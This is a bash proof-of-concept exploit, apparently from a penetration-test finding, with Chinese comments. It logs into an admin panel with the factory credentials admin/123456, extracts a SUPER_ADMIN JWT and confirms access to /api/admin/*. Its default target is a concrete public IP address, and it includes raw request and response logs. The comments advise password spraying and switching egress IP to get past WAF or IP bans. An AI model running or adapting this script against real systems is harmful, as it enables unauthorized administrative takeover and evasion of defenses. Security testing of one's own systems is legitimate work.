#!/usr/bin/env bash
# 管理后台 /api/auth/admin/login 默认口令 admin/123456 → SUPER_ADMIN JWT
# 来源：task#19 finding_id=101（2026-11-04 本机 macOS curl 实测，status=confirmed）
#
# 前置条件：
#   - 目标 http://<TARGET>:8085 可达；
#   - 登录接口 /api/auth/admin/login 位于 /api/auth/ 免认证白名单内，无需任何凭据即可调用；
#   - 无验证码、无失败锁定/限速（实测直接命中）；
#   - admin 账号存在且未修改出厂默认口令 admin/123456。
#
# 失败时的常见原因：
#   - code!=200 / message 提示凭据错误 → 默认口令已被修改，换字典做在线喷洒（注意先确认无频控）；
#   - 响应要求验证码/图形码字段 → 接口加了校验，本打法不适用；
#   - 403/连接重置 → 目标有 IP 封禁或 WAF，换出口再试。

TARGET="${1:-203.195.240.231:8085}"

# 步骤 1：默认口令登录，拿 SUPER_ADMIN JWT
# 判据：HTTP 200 且 {"code":200,"message":"操作成功","data":{"access_token":"eyJ...","admin":{"role":"SUPER_ADMIN","id":1,"username":"admin"}}}
curl -s -X POST "http://${TARGET}/api/auth/admin/login" \
  -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":"123456"}'

# 步骤 2：自动提取 access_token 并验证管理面可达（越权面覆盖全部 /api/admin/*）
# 判据：{"code":200,"data":{"id":1,"username":"admin","real_name":"超级管理员","role":"SUPER_ADMIN"}}
TOKEN=$(curl -s -X POST "http://${TARGET}/api/auth/admin/login" \
  -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":"123456"}' \
  | python3 -c 'import sys,json; print(json.load(sys.stdin)["data"]["access_token"])')

curl -s -H "Authorization: Bearer ${TOKEN}" "http://${TARGET}/api/admin/me"

# ---- 原始请求/回显（实测留存）----
# POST /api/auth/admin/login HTTP/1.1
# Host: <TARGET>
# Content-Type: application/json
#
# {"username":"admin","password":"123456"}
# → HTTP/1.1 200
# {"code":200,"message":"操作成功","data":{"access_token":"eyJhbGciOiJIUzUxMiJ9...","admin":{"role":"SUPER_ADMIN","id":1,"username":"admin"}}}
#
# GET /api/admin/me HTTP/1.1
# Host: <TARGET>
# Authorization: Bearer eyJhbGciOiJIUzUxMiJ9...
# → HTTP/1.1 200
# {"code":200,"data":{"id":1,"username":"admin","real_name":"超级管理员","role":"SUPER_ADMIN"}}